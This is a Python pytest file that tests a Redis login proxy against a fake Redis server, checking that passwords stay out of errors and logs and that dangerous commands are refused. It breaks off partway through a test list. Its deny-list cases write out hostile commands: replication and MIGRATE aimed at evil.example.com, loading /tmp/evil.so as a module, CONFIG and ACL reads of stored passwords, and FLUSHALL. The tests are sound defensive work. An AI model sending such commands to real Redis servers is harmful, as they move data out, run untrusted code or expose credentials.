# =============================================================================
# MIT License
# Copyright (c) 2024 RocketRide Inc.
#
# Permission is hereby granted, free of charge, to any person obtaining a copy
# of this software and associated documentation files (the "Software"), to deal
# in the Software without restriction, including without limitation the rights
# to use, copy, modify, merge, publish, distribute, sublicense, and/or sell
# copies of the Software, and to permit persons to whom the Software is
# furnished to do so, subject to the following conditions:
#
# The above copyright notice and this permission notice shall be included in
# all copies or substantial portions of the Software.
#
# THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS OR
# IMPLIED, INCLUDING BUT NOT LIMITED TO THE WARRANTIES OF MERCHANTABILITY,
# FITNESS FOR A PARTICULAR PURPOSE AND NONINFRINGEMENT. IN NO EVENT SHALL THE
# AUTHORS OR COPYRIGHT HOLDERS BE LIABLE FOR ANY CLAIM, DAMAGES OR OTHER
# LIABILITY, WHETHER IN AN ACTION OF CONTRACT, TORT OR OTHERWISE, ARISING FROM,
# OUT OF OR IN CONNECTION WITH THE SOFTWARE OR THE USE OR OTHER DEALINGS IN THE
# SOFTWARE.
# =============================================================================

"""
Tests for ai.egress.login.redis: the Redis terminator, over real sockets.

The terminator runs against a fake lane (a LoginLane whose engine and grant
answers are the test's, its admit, open, track and close_engine the real
ones) and an in-test fake Redis that speaks RESP2 and RESP3: AUTH as an ACL
user or with the password alone, a server before 6.0 that takes the password
alone, HELLO, TLS when given a context, and a few commands (PING, SELECT,
SET, GET; GET slow: a reply that takes its time; GET garbled: a reply that
is not RESP; EXEC: an array with a push between its elements, sent in two
parts; CLIENT SETINFO and SETNAME; CONFIG and ACL, answered with the
password, so one relayed would leak it). Any other command is answered
``-ERR unknown command``, which still shows it was relayed.
"""

from __future__ import annotations

import asyncio
import contextlib
import datetime
import hashlib
import ipaddress
import logging
import ssl
from types import SimpleNamespace
from typing import Any, Dict, List, Optional, Tuple

import pytest

from ai.egress.connection_test import run_connection_test
from ai.egress.credential_types import Template, TypeTimeouts
from ai.egress.identity import EngineRef, Grant
from ai.egress.label import Label
from ai.egress.login import redis as redis_login
from ai.egress.login.lane import (
    LoginLane,
    LoginRefused,
    TlsPolicy,
    Upstream,
    redis_login_database,
    redis_sslmode,
)
from ai.egress.login.redis import (
    AUTH_AFTER_LOGIN,
    BUSY,
    CLIENT_REFUSED,
    EVERY_DATABASE,
    GRAPH_CONFIG_REFUSED,
    INFO_REFUSED,
    INLINE,
    LOAD_CSV,
    LOGIN_FAILED,
    MAX_NAME,
    NAME_NUL,
    NAME_TOO_LONG,
    NEEDS_USER,
    NOT_LOCAL,
    NOT_RELAYED,
    RESET_REFUSED,
    SCRIPT_LIBRARY,
    SCRIPTS,
    SELECT_FAILED,
    SERVER_EGRESS,
    SERVER_SETTINGS,
    SERVER_WIDE,
    UPSTREAM_REFUSALS,
    RedisTerminator,
    _check,
    _Replies,
)

TOKEN = 'rr-engine-token-' + 'R3d' * 14
ENGINE = 'engine-1'
UPSTREAM_USER = 'realuser_writer'
UPSTREAM_PASSWORD = 'upstream-Pa55word-' + 'K9z' * 6
CONTROL = '0123456789abcdef0123456789abcdef'
CONTROL_ID = f'=control/{CONTROL}'
LOGIN_USER = 'redis/' + str(Label(CONTROL, 'tool_redis_1', ('write',)))

# =============================================================================
# THE WIRE, AS A TEST SPEAKS IT
# =============================================================================


class Err(str):
    """An error reply's text."""


def command(*args: Any) -> bytes:
    """A command as a RESP array of bulk strings."""
    parts = [arg if isinstance(arg, bytes) else str(arg).encode() for arg in args]
    return b'*%d\r\n' % len(parts) + b''.join(b'$%d\r\n%s\r\n' % (len(part), part) for part in parts)


async def frame(reader: asyncio.StreamReader) -> Any:
    """One reply: a str for +, Err for -, int, bytes or None for a bulk, a list, a dict for a RESP3 map."""
    line = await asyncio.wait_for(reader.readuntil(b'\r\n'), 5)
    kind, body = line[:1], line[1:-2]
    if kind == b'+':
        return body.decode()
    if kind == b'-':
        return Err(body.decode())
    if kind == b':':
        return int(body)
    if kind == b'_':
        return None
    if kind == b'$':
        size = int(body)
        return None if size < 0 else (await asyncio.wait_for(reader.readexactly(size + 2), 5))[:-2]
    if kind == b'*':
        return [await frame(reader) for _ in range(int(body))]
    if kind == b'%':
        found = {}
        for _ in range(int(body)):
            key = await frame(reader)
            found[key] = await frame(reader)
        return found
    raise AssertionError(f'not a reply: {line!r}')


async def closed(reader: asyncio.StreamReader) -> bool:
    """True when the stream ends with nothing more on it; a reset counts as closed."""
    try:
        return await asyncio.wait_for(reader.read(), 5) == b''
    except (ConnectionError, OSError):
        return True


async def read_command(reader: asyncio.StreamReader) -> List[bytes]:
    """One command as a server reads it (the fake's side)."""
    line = await reader.readuntil(b'\r\n')
    assert line[:1] == b'*', f'the fake was sent {line!r}'
    args = []
    for _ in range(int(line[1:-2])):
        size = int((await reader.readuntil(b'\r\n'))[1:-2])
        args.append((await reader.readexactly(size + 2))[:-2])
    return args


def run(coro):
    return asyncio.run(asyncio.wait_for(coro, 30))


# =============================================================================
# A FAKE REDIS
# =============================================================================


class FakeRedis:
    """
    A Redis for one test: its user and password, its version, its TLS, and what it saw.

    ``user`` empty is a server with ``requirepass`` only (AUTH with the
    password alone, or the user ``default``); ``user`` and ``password`` both
    empty, a server that asks for no login. ``old`` is a server before 6.0:
    AUTH with two arguments is ``wrong number of arguments``. ``refusal``, when
    given, is the error line every AUTH and HELLO is answered with;
    ``select_refusal``, the one every SELECT is answered with.
    """

    #: EXEC's answer: a two-element array with a push between its elements, in two parts
    EXEC_FIRST = b'*2\r\n+OK\r\n>2\r\n$10\r\ninvalidate\r\n*1\r\n$1\r\nk\r\n'
    EXEC_REST = b':1\r\n'

    def __init__(
        self,
        *,
        user: str = UPSTREAM_USER,
        password: str = UPSTREAM_PASSWORD,
        old: bool = False,
        tls: Optional[ssl.SSLContext] = None,
        refusal: Optional[bytes] = None,
        select_refusal: Optional[bytes] = None,
    ) -> None:
        self.user = user.encode()
        self.password = password.encode()
        self.old = old
        self.tls = tls
        self.refusal = refusal
        self.select_refusal = select_refusal
        self.auths: List[List[bytes]] = []
        self.hellos: List[List[bytes]] = []
        self.commands: List[List[bytes]] = []
        self.tls_sessions = 0
        self.data: Dict[Tuple[bytes, bytes], bytes] = {}
        self.port = 0
        self._server: Optional[asyncio.base_events.Server] = None

    async def start(self) -> 'FakeRedis':
        self._server = await asyncio.start_server(self._handle, '127.0.0.1', 0, ssl=self.tls)
        self.port = self._server.sockets[0].getsockname()[1]
        return self

    def close(self) -> None:
        if self._server is not None:
            self._server.close()

    def _accepts(self, given: List[bytes]) -> bool:
        if len(given) == 1:
            return self.user in (b'', b'default') and given[0] == self.password
        return len(given) == 2 and given[0] == (self.user or b'default') and given[1] == self.password

    @staticmethod
    def _hello(proto: int) -> bytes:
        if proto == 3:
            return b'%3\r\n+server\r\n+redis\r\n+proto\r\n:3\r\n+id\r\n:7\r\n'
        return b'*6\r\n$6\r\nserver\r\n$5\r\nredis\r\n$5\r\nproto\r\n:2\r\n$2\r\nid\r\n:7\r\n'

    async def _handle(self, reader, writer) -> None:
        if writer.get_extra_info('ssl_object') is not None:
            self.tls_sessions += 1
        authed = not self.user and not self.password
        db = b'0'
        secret = b'$%d\r\n%s\r\n' % (len(self.password), self.password)
        try:
            while True:
                args = await read_command(reader)
                name = args[0].upper()
                out: Optional[bytes] = None
                if name == b'AUTH':
                    self.auths.append(args[1:])
                    if self.refusal is not None:
                        out = self.refusal
                    elif len(args) == 3 and self.old:
                        out = b"-ERR wrong number of arguments for 'auth' command\r\n"
                    elif self._accepts(args[1:]):
                        authed, out = True, b'+OK\r\n'
                    else:
                        out = b'-WRONGPASS invalid username-password pair or user is disabled.\r\n'
                elif name == b'HELLO':
                    self.hellos.append(args[1:])
                    given = args[3:5] if len(args) >= 5 and args[2].upper() == b'AUTH' else None
                    if self.refusal is not None:
                        out = self.refusal
                    elif given is not None and not self._accepts(given):
                        out = b'-WRONGPASS invalid username-password pair or user is disabled.\r\n'
                    elif given is None and not authed:
                        out = b'-NOAUTH HELLO must be called with the client already authenticated\r\n'
                    else:
                        authed, out = True, self._hello(int(args[1]))
                elif not authed:
                    out = b'-NOAUTH Authentication required.\r\n'
                else:
                    self.commands.append(args)
                    if name == b'PING':
                        out = b'+PONG\r\n'
                    elif name == b'SELECT' and self.select_refusal is not None:
                        out = self.select_refusal
                    elif name == b'SELECT':
                        db, out = args[1], b'+OK\r\n'
                    elif name == b'MULTI':
                        out = b'+OK\r\n'
                    elif name == b'EXEC':
                        writer.write(self.EXEC_FIRST)
                        await writer.drain()
                        await asyncio.sleep(0.3)
                        out = self.EXEC_REST
                    elif name == b'SET':
                        self.data[(db, args[1])], out = args[2], b'+OK\r\n'
                    elif name == b'GET' and args[1:] == [b'slow']:
                        await asyncio.sleep(0.3)
                        out = b'+DONE\r\n'
                    elif name == b'GET' and args[1:] == [b'garbled']:
                        out = b'?not resp\r\n'
                    elif name == b'GET':
                        value = self.data.get((db, args[1]))
                        out = b'$-1\r\n' if value is None else b'$%d\r\n%s\r\n' % (len(value), value)
                    elif name == b'CLIENT' and args[1].upper() in (b'SETINFO', b'SETNAME'):
                        out = b'+OK\r\n'
                    elif name in (b'CONFIG', b'ACL'):
                        # CONFIG GET requirepass, ACL GETUSER / LIST: the password, as a real server leaks it
                        out = b'*2\r\n$11\r\nrequirepass\r\n' + secret
                    elif name == b'QUIT':
                        writer.write(b'+OK\r\n')
                        await writer.drain()
                        return
                    else:
                        out = b'-ERR unknown command\r\n'
                if out is not None:
                    writer.write(out)
                    await writer.drain()
        except (asyncio.IncompleteReadError, ConnectionError, OSError):
            pass
        finally:
            writer.close()


# =============================================================================
# THE LANE AND THE STACK
# =============================================================================


class FakeLane(LoginLane):
    """The test's engine and grant answers; the real admit, open, epoch, track, close and login slots."""

    def __init__(
        self,
        port: int,
        *,
        user: str = UPSTREAM_USER,
        password: str = UPSTREAM_PASSWORD,
        targets: Tuple[str, ...] = ('0', '3'),
        tls: Optional[TlsPolicy] = None,
        refusal: Optional[Exception] = None,
    ) -> None:
        super().__init__(None, None, allow_private=True, hosted=False, connect_timeout=2.0)  # type: ignore[arg-type]
        self.port = port
        self.user = user
        self.password = password
        self.targets = targets
        self.tls = tls or TlsPolicy('disable')
        self.refusal = refusal
        self.logins: List[Tuple[str, str, str, str]] = []
        self.pending_taken = 0

    def pending_login(self, writer):
        self.pending_taken += 1
        return super().pending_login(writer)

    async def engine_by_token(self, token, peer):
        if token != TOKEN:
            raise LoginRefused('unknown_engine', 'The calling engine is not one of this server')
        return EngineRef(ENGINE)

    async def authorize(self, protocol, user, database, engine):
        self.logins.append((protocol, user, database, engine.engine_id))
        if self.refusal is not None:
            raise self.refusal
        grant = Grant(
            control_id=CONTROL_ID,
            account='tool_redis_1',
            provider='redis',
            origin=f'redis://127.0.0.1:{self.port}',
            secrets={'password': self.password},
            scopes=('write',),
            targets=self.targets,
        )
        # the lane's own choice of db for a redis login, then its own admit
        database = redis_login_database(grant.targets, database)
        self.admit(grant, database)
        upstream = Upstream(
            protocol='redis',
            host='localhost',
            port=self.port,
            addresses=(ipaddress.ip_address('127.0.0.1'),),
            user=self.user,
            password=self.password,
            database=database,
            tls=self.tls,
            engine_id=engine.engine_id,
            control_id=CONTROL_ID,
        )
        return grant, upstream


@contextlib.asynccontextmanager
async def stack(server: Optional[FakeRedis] = None, *, refusal_drain: float = 2.0, **lane_options):
    server = await (server or FakeRedis()).start()
    lane = FakeLane(server.port, **lane_options)
    terminator = RedisTerminator(lane, login_timeout=5.0, pre_proof_timeout=5.0, refusal_drain=refusal_drain)
    listener = await asyncio.start_server(terminator.handle, '127.0.0.1', 0)
    try:
        yield SimpleNamespace(server=server, lane=lane, port=listener.sockets[0].getsockname()[1])
    finally:
        listener.close()
        server.close()


async def node(port: int, *first: bytes) -> Tuple[asyncio.StreamReader, asyncio.StreamWriter]:
    """A node's connection, with its first commands sent."""
    reader, writer = await asyncio.open_connection('127.0.0.1', port)
    if first:
        writer.write(b''.join(first))
        await writer.drain()
    return reader, writer


async def logged_in(port: int) -> Tuple[asyncio.StreamReader, asyncio.StreamWriter]:
    """A node logged in with AUTH, as redis-py logs in under RESP2."""
    reader, writer = await node(port, command('AUTH', LOGIN_USER, TOKEN))
    assert await frame(reader) == 'OK'
    return reader, writer


# =============================================================================
# THE LOGIN
# =============================================================================


def test_auth_logs_in_as_the_connections_user_and_a_command_is_relayed():
    async def scenario():
        async with stack() as s:
            reader, writer = await logged_in(s.port)
            assert s.lane.logins == [('redis', LOGIN_USER, '0', ENGINE)]
            assert s.server.auths == [[UPSTREAM_USER.encode(), UPSTREAM_PASSWORD.encode()]]
            writer.write(command('SET', 'k', 'v') + command('GET', 'k'))
            assert [await frame(reader), await frame(reader)] == ['OK', b'v']
            assert s.server.commands == [[b'SET', b'k', b'v'], [b'GET', b'k']]
            assert s.lane.open_sessions() == 2
            writer.close()

    run(scenario())


def test_hello_3_with_auth_is_negotiated_upstream_and_its_map_relayed():
    async def scenario():
        async with stack() as s:
            reader, writer = await node(s.port, command('HELLO', 3, 'AUTH', LOGIN_USER, TOKEN, 'SETNAME', 'node-7'))
            answer = await frame(reader)
            assert answer['proto'] == 3 and answer['server'] == 'redis'
            assert s.server.hellos == [
                [b'3', b'AUTH', UPSTREAM_USER.encode(), UPSTREAM_PASSWORD.encode(), b'SETNAME', b'node-7']
            ]
            writer.write(command('PING'))
            assert await frame(reader) == 'PONG'
            writer.close()

    run(scenario())


def test_a_command_before_auth_is_answered_noauth_and_the_login_still_awaited():
    async def scenario():
        async with stack() as s:
            reader, writer = await node(s.port, command('PING'), command('HELLO', 3))
            assert await frame(reader) == 'NOAUTH Authentication required.'
            assert (await frame(reader)).startswith('NOAUTH HELLO must be called')
            writer.write(command('AUTH', LOGIN_USER, TOKEN))
            assert await frame(reader) == 'OK'
            # nothing sent before the login reached the database
            assert s.server.commands == [] and s.lane.logins == [('redis', LOGIN_USER, '0', ENGINE)]
            writer.close()

    run(scenario())


def test_auth_with_the_password_alone_is_refused_wrongpass_saying_a_username_is_needed():
    async def scenario():
        async with stack() as s:
            reader, writer = await node(s.port, command('AUTH', TOKEN))
            answer = await frame(reader)
            assert isinstance(answer, Err) and answer == f'WRONGPASS {NEEDS_USER}'
            assert 'username' in answer and TOKEN not in answer
            assert await closed(reader)
            assert s.lane.logins == [] and s.server.auths == []
            writer.close()

    run(scenario())


def test_a_wrong_token_is_refused_wrongpass_before_any_grant():
    async def scenario():
        async with stack() as s:
            reader, writer = await node(s.port, command('AUTH', LOGIN_USER, 'not-the-token'))
            assert await frame(reader) == 'WRONGPASS The calling engine is not one of this server'
            assert await closed(reader)
            assert s.lane.logins == [] and s.server.auths == []
            writer.close()

    run(scenario())


def test_an_inline_command_before_auth_is_refused():
    async def scenario():
        async with stack() as s:
            reader, writer = await node(s.port, b'AUTH user pass\r\n')
            assert await frame(reader) == f'ERR {INLINE}'
            assert await closed(reader)
            writer.close()

    run(scenario())


def test_a_command_before_auth_past_redis_own_limits_is_refused():
    async def scenario():
        async with stack() as s:
            reader, writer = await node(s.port, command('AUTH', LOGIN_USER, 'x' * (17 * 1024)))
            assert (await frame(reader)).startswith('ERR a command before AUTH is larger')
            assert await closed(reader)
            writer.close()

    run(scenario())


def test_the_databases_refusal_reaches_the_node_in_the_lanes_words_never_its_own(caplog):
    caplog.set_level(logging.INFO, logger='ai.egress.login.redis')
    # a server whose error names the real user and repeats the password, as an "unknown command" error does
    refusal = f'-WRONGPASS bad password {UPSTREAM_PASSWORD} for {UPSTREAM_USER}\r\n'.encode()

    async def scenario():
        async with stack(FakeRedis(refusal=refusal)) as s:
            reader, writer = await node(s.port, command('AUTH', LOGIN_USER, TOKEN))
            answer = await frame(reader)
            assert answer == f'WRONGPASS {UPSTREAM_REFUSALS["WRONGPASS"]}'
            assert UPSTREAM_USER not in answer and UPSTREAM_PASSWORD not in answer
            assert await closed(reader)
            writer.close()

    run(scenario())
    # the database's words go to the server log, the password blanked; the token and the label never
    assert 'bad password [redacted]' in caplog.text
    assert UPSTREAM_PASSWORD not in caplog.text and TOKEN not in caplog.text and LOGIN_USER not in caplog.text


#: A password longer than the log keeps of an error: hex, so nothing else in the log matches 8 characters of it
LONG_PASSWORD = ''.join(hashlib.sha256(str(index).encode()).hexdigest() for index in range(24))


@pytest.mark.parametrize(
    'refusal',
    [
        # the whole password, past the log's cut
        f'-WRONGPASS bad password {LONG_PASSWORD}\r\n',
        # an unknown command's error echoes its arguments, cut short by Redis: the cut password escapes the blanking
        f"-ERR unknown command 'AUTH', with args beginning with: '{UPSTREAM_USER}' '{LONG_PASSWORD[:100]}' \r\n",
    ],
)
def test_no_part_of_a_long_password_in_the_databases_error_reaches_the_log(caplog, refusal):
    caplog.set_level(logging.INFO, logger='ai.egress.login.redis')

    async def scenario():
        server = FakeRedis(password=LONG_PASSWORD, refusal=refusal.encode())
        async with stack(server, password=LONG_PASSWORD) as s:
            reader, writer = await node(s.port, command('AUTH', LOGIN_USER, TOKEN))
            answer = await frame(reader)
            assert answer in (f'WRONGPASS {UPSTREAM_REFUSALS["WRONGPASS"]}', f'ERR {LOGIN_FAILED}')
            writer.close()

    run(scenario())
    assert 'refused a login lane login' in caplog.text
    assert 'with args beginning with' not in caplog.text
    leaked = [
        LONG_PASSWORD[at : at + 8] for at in range(len(LONG_PASSWORD) - 7) if LONG_PASSWORD[at : at + 8] in caplog.text
    ]
    assert leaked == []


def test_an_error_code_the_lane_does_not_name_is_err_with_its_fixed_words():
    async def scenario():
        async with stack(FakeRedis(refusal=b'-WEIRD something about realuser_writer\r\n')) as s:
            reader, writer = await node(s.port, command('AUTH', LOGIN_USER, TOKEN))
            assert await frame(reader) == "ERR the database refused the connection's login"
            writer.close()

    run(scenario())


def test_a_server_before_6_is_asked_again_with_the_password_alone():
    async def scenario():
        async with stack(FakeRedis(user='', old=True), user='') as s:
            await logged_in(s.port)
            # a connection with no user sends the password alone at once
            assert s.server.auths == [[UPSTREAM_PASSWORD.encode()]]
        async with stack(FakeRedis(user='', old=True)) as s:
            await logged_in(s.port)
            assert s.server.auths == [
                [UPSTREAM_USER.encode(), UPSTREAM_PASSWORD.encode()],
                [UPSTREAM_PASSWORD.encode()],
            ]

    run(scenario())


def test_a_database_with_no_login_gets_no_auth():
    async def scenario():
        async with stack(FakeRedis(user='', password=''), user='', password='') as s:
            reader, writer = await logged_in(s.port)
            writer.write(command('PING'))
            assert await frame(reader) == 'PONG'
            assert s.server.auths == []
            writer.close()

    run(scenario())


@pytest.mark.parametrize('hello', [False, True])
def test_a_grant_without_db_0_logs_in_with_a_select_of_its_first_granted_db(hello):
    # The login is admitted for the grant's first db index and selects it itself:
    # the node's first command already runs there
    async def scenario():
        async with stack(targets=('sales', '5', '3')) as s:
            if hello:
                reader, writer = await node(s.port, command('HELLO', 3, 'AUTH', LOGIN_USER, TOKEN))
                assert (await frame(reader))['proto'] == 3
            else:
                reader, writer = await logged_in(s.port)
            assert s.lane.logins == [('redis', LOGIN_USER, '0', ENGINE)]
            assert s.server.commands == [[b'SELECT', b'5']]
            writer.write(command('SET', 'k', 'v') + command('GET', 'k'))
            assert [await frame(reader), await frame(reader)] == ['OK', b'v']
            assert s.server.data == {(b'5', b'k'): b'v'}
            writer.close()

    run(scenario())


@pytest.mark.parametrize(
    'refusal, answer',
    [
        (b'-ERR DB index is out of range\r\n', f'ERR {SELECT_FAILED}'),
        (b'-ERR SELECT is not allowed in cluster mode\r\n', f'ERR {SELECT_FAILED}'),
        (
            b"-NOPERM this user has no permissions to run the 'select' command\r\n",
            f'NOPERM {UPSTREAM_REFUSALS["NOPERM"]}',
        ),
    ],
)
def test_a_grant_without_db_0_whose_login_select_is_refused_is_refused_the_login(refusal, answer):
    async def scenario():
        async with stack(FakeRedis(select_refusal=refusal), targets=('3',)) as s:
            # a command pipelined behind the login never reaches the database
            reader, writer = await node(s.port, command('AUTH', LOGIN_USER, TOKEN), command('SET', 'k', 'v'))
            assert await frame(reader) == answer
            assert await closed(reader)
            assert s.server.commands == [[b'SELECT', b'3']] and s.server.data == {}
            writer.close()

    run(scenario())


def test_a_grant_without_db_0_relays_a_select_to_a_granted_db_and_refuses_any_other():
    async def scenario():
        async with stack(targets=('3', '7')) as s:
            reader, writer = await logged_in(s.port)
            writer.write(command('SELECT', 7))
            assert await frame(reader) == 'OK'
            writer.write(command('SELECT', 0))
            assert await frame(reader) == 'ERR the connection does not allow database 0: the session ends'
            assert await closed(reader)
            assert s.server.commands == [[b'SELECT', b'3'], [b'SELECT', b'7']]
            writer.close()

    run(scenario())


def test_a_grant_that_lists_no_db_is_refused_at_login():
    async def scenario():
        async with stack(targets=()) as s:
            reader, writer = await node(s.port, command('AUTH', LOGIN_USER, TOKEN))
            assert await frame(reader) == "NOPERM The connection does not allow the database '0'"
            assert s.server.auths == []
            writer.close()

    run(scenario())


@pytest.mark.parametrize(
    'targets, chosen',
    [(('0', '3'), '0'), (('3', '0'), '0'), (('3', '5'), '3'), (('sales', '7'), '7'), ((), '0'), (('sales',), '0')],
)
def test_a_redis_login_is_admitted_for_db_0_else_the_grants_first_db_index(targets, chosen):
    assert redis_login_database(targets, '0') == chosen


@pytest.mark.parametrize(
    'code, error',
    [('not_held', 'NOPERM'), ('bad_user', 'WRONGPASS'), ('bad_destination', 'ERR'), ('upstream_unreachable', 'ERR')],
)
def test_lane_refusals_reach_the_node_under_their_code(code, error):
    async def scenario():
        async with stack(refusal=LoginRefused(code, 'the lane says no')) as s:
            reader, writer = await node(s.port, command('AUTH', LOGIN_USER, TOKEN))
            assert await frame(reader) == f'{error} the lane says no'
            writer.close()

    run(scenario())


def test_a_busy_engine_is_told_as_redis_says_it_has_no_clients_left():
    async def scenario():
        async with stack(refusal=LoginRefused('busy', 'This engine has too many logins waiting')) as s:
            reader, writer = await node(s.port, command('AUTH', LOGIN_USER, TOKEN))
            assert await frame(reader) == f'ERR {BUSY}'
            writer.close()

    run(scenario())


def test_a_connection_from_another_machine_is_refused_before_anything_is_read():
    class RemoteWriter:
        transport = None

        def __init__(self) -> None:
            self.written: List[bytes] = []

        def get_extra_info(self, name: str) -> Any:
            return ('203.0.113.9', 50000) if name == 'peername' else None

        def write(self, data: bytes) -> None:
            self.written.append(data)

        def close(self) -> None:
            pass

    async def scenario():
        lane = FakeLane(1)
        writer = RemoteWriter()
        await RedisTerminator(lane).handle(None, writer)  # type: ignore[arg-type]
        assert writer.written == [f'-ERR {NOT_LOCAL}\r\n'.encode()]
        assert lane.pending_taken == 0 and lane.logins == []

    run(scenario())


# =============================================================================
# AFTER THE LOGIN
# =============================================================================


@pytest.mark.parametrize(
    'sent',
    [command('AUTH', 'other', 'secret'), command('HELLO', 3, 'AUTH', 'other', 'secret'), command('auth', 'secret')],
)
def test_another_login_after_the_login_is_refused_and_never_relayed(sent):
    async def scenario():
        async with stack() as s:
            reader, writer = await logged_in(s.port)
            writer.write(sent)
            assert await frame(reader) == f'ERR {AUTH_AFTER_LOGIN}'
            assert await closed(reader)
            assert len(s.server.auths) == 1 and s.server.hellos == [] and s.server.commands == []
            writer.close()

    run(scenario())


def test_select_to_a_granted_db_is_relayed_and_to_any_other_refused():
    async def scenario():
        async with stack() as s:
            reader, writer = await logged_in(s.port)
            writer.write(command('SELECT', 3))
            assert await frame(reader) == 'OK'
            writer.write(command('SELECT', 5))
            assert await frame(reader) == 'ERR the connection does not allow database 5: the session ends'
            assert await closed(reader)
            assert s.server.commands == [[b'SELECT', b'3']]
            writer.close()

    run(scenario())


@pytest.mark.parametrize(
    'sent',
    [
        command('SELECT', '03'),
        command('SELECT', '+3'),
        command('MOVE', 'k', 5),
        command('COPY', 'a', 'b', 'DB', 5, 'REPLACE'),
    ],
)
def test_a_command_that_reaches_a_db_not_granted_is_refused(sent):
    async def scenario():
        async with stack() as s:
            reader, writer = await logged_in(s.port)
            writer.write(sent)
            answer = await frame(reader)
            assert answer.startswith('ERR the connection does not allow') and answer.endswith('the session ends')
            assert await closed(reader)
            assert s.server.commands == []
            writer.close()

    run(scenario())


def test_move_and_copy_to_a_granted_db_are_relayed():
    async def scenario():
        async with stack() as s:
            reader, writer = await logged_in(s.port)
            writer.write(command('MOVE', 'k', 3) + command('COPY', 'a', 'b', 'db', 3))
            assert [await frame(reader), await frame(reader)] == ['ERR unknown command', 'ERR unknown command']
            assert [args[0] for args in s.server.commands] == [b'MOVE', b'COPY']
            writer.close()

    run(scenario())


@pytest.mark.parametrize(
    'sent, words',
    [
        (command('MIGRATE', 'evil.example.com', 6379, 'k', 0, 1000, 'AUTH', 'x'), 'MIGRATE makes the database'),
        (command('REPLICAOF', 'evil.example.com', 6379), 'REPLICAOF makes the database'),
        (command('SLAVEOF', 'evil.example.com', 6379), 'SLAVEOF makes the database'),
        (command('CLUSTER', 'MEET', '10.0.0.1', 6379), f'CLUSTER {NOT_RELAYED}'),
        (command('SWAPDB', 0, 3), f'SWAPDB {SERVER_WIDE}'),
        (command('RESET'), RESET_REFUSED),
        (command('FLUSHALL'), 'FLUSHALL reaches every database'),
        (command('PSYNC', '?', -1), 'PSYNC reaches every database'),
        (command('SENTINEL', 'MONITOR', 'm', 'evil.example.com', 6379, 1), f'SENTINEL {SERVER_EGRESS}'),
        (command('module', 'LOAD', '/tmp/evil.so'), f'MODULE {SERVER_EGRESS}'),
        (command('EVAL', "return redis.call('SELECT', 9)", 0), f'EVAL {SCRIPTS}'),
        (command('EVALSHA', 'a' * 40, 0), f'EVALSHA {SCRIPTS}'),
        (command('EVAL_RO', 'return 1', 0), f'EVAL_RO {SCRIPTS}'),
        (command('EVALSHA_RO', 'a' * 40, 0), f'EVALSHA_RO {SCRIPTS}'),
        (command('FCALL', 'f', 0), f'FCALL {SCRIPTS}'),
        (command('fcall_ro', 'f', 0), f'FCALL_RO {SCRIPTS}'),
        (command('SCRIPT', 'LOAD', 'return 1'), f'SCRIPT {SCRIPT_LIBRARY}'),
        (command('FUNCTION', 'RESTORE', b'\x00'), f'FUNCTION {SCRIPT_LIBRARY}'),
    ],
)
def test_commands_the_lane_never_relays_end_the_session(sent, words):
    async def scenario():
        async with stack() as s:
            reader, writer = await logged_in(s.port)
            writer.write(sent)
            assert (await frame(reader)).startswith(f'ERR {words}')
            assert await closed(reader)
            assert s.server.commands == []
            writer.close()

    run(scenario())


# =============================================================================
# THE ALLOW-LIST
# =============================================================================


async def _everything_after(port: int, sent: bytes) -> bytes:
    """Log in, send the commands, and read every byte the node gets until the lane closes."""
    reader, writer = await logged_in(port)
    writer.write(sent)
    try:
        return await asyncio.wait_for(reader.read(), 5)
    finally:
        writer.close()


@pytest.mark.parametrize(
    'sent, words',
    [
        # a server whose only login is requirepass: CONFIG GET reads the connection's own password
        (command('CONFIG', 'GET', 'requirepass'), f'CONFIG {SERVER_SETTINGS}'),
        (command('config', 'get', 'masterauth'), f'CONFIG {SERVER_SETTINGS}'),
        (command('Config', 'GET', '*'), f'CONFIG {SERVER_SETTINGS}'),
        (command('CONFIG', 'SET', 'requirepass', 'x'), f'CONFIG {SERVER_SETTINGS}'),
        (command('CONFIG', 'SET', 'dir', '/tmp'), f'CONFIG {SERVER_SETTINGS}'),
        # ACL: users and their password hashes
        (command('ACL', 'GETUSER', 'default'), f'ACL {SERVER_SETTINGS}'),
        (command('acl', 'LIST'), f'ACL {SERVER_SETTINGS}'),
        (command('ACL', 'SETUSER', 'x', 'on', '>p', '~*', '+@all'), f'ACL {SERVER_SETTINGS}'),
    ],
)
def test_config_and_acl_are_refused_and_the_stored_password_never_reaches_the_node(sent, words):
    async def scenario():
        async with stack(FakeRedis(user=''), user='') as s:
            everything = await _everything_after(s.port, sent)
            assert everything == f'-ERR {words}\r\n'.encode()
            assert UPSTREAM_PASSWORD.encode() not in everything
            assert s.server.commands == []

    run(scenario())


@pytest.mark.parametrize(
    'sent, words',
    [
        # every client's commands, from every db
        (command('MONITOR'), f'MONITOR {EVERY_DATABASE}'),
        (command('monitor'), f'MONITOR {EVERY_DATABASE}'),
        (command('SLOWLOG', 'GET', 10), f'SLOWLOG {EVERY_DATABASE}'),
        (command('CLIENT', 'LIST'), CLIENT_REFUSED),
        (command('client', 'kill', 'ID', 7), CLIENT_REFUSED),
        (command('CLIENT', 'REPLY', 'OFF'), CLIENT_REFUSED),
        (command('CLIENT', 'TRACKING', 'ON', 'BCAST'), CLIENT_REFUSED),
        (command('INFO'), INFO_REFUSED),
        (command('INFO', 'keyspace'), INFO_REFUSED),
        (command('info', 'KeySpace'), INFO_REFUSED),
        (command('INFO', 'server', 'clients'), INFO_REFUSED),
        # keyspace notifications name the keys of every db; pub/sub channels belong to no db
        (command('PSUBSCRIBE', '__keyspace@*__:*'), f'PSUBSCRIBE {EVERY_DATABASE}'),
        (command('SUBSCRIBE', '__keyevent@0__:set'), f'SUBSCRIBE {EVERY_DATABASE}'),
        (command('PUBSUB', 'CHANNELS'), f'PUBSUB {EVERY_DATABASE}'),
        (command('PUBLISH', 'c', 'm'), f'PUBLISH {EVERY_DATABASE}'),
        # the whole server
        (command('flushall', 'ASYNC'), f'FLUSHALL {EVERY_DATABASE}'),
        (command('DEBUG', 'SLEEP', 0), f'DEBUG {SERVER_WIDE}'),
        (command('SAVE'), f'SAVE {SERVER_WIDE}'),
        (command('BGSAVE'), f'BGSAVE {SERVER_WIDE}'),
        (command('BGREWRITEAOF'), f'BGREWRITEAOF {SERVER_WIDE}'),
        (command('SHUTDOWN', 'NOSAVE'), f'SHUTDOWN {SERVER_WIDE}'),
        (command('GRAPH.CONFIG', 'SET', 'RESULTSET_SIZE', 1), GRAPH_CONFIG_REFUSED),
        (command('graph.config', 'set', 'TIMEOUT', 1), GRAPH_CONFIG_REFUSED),
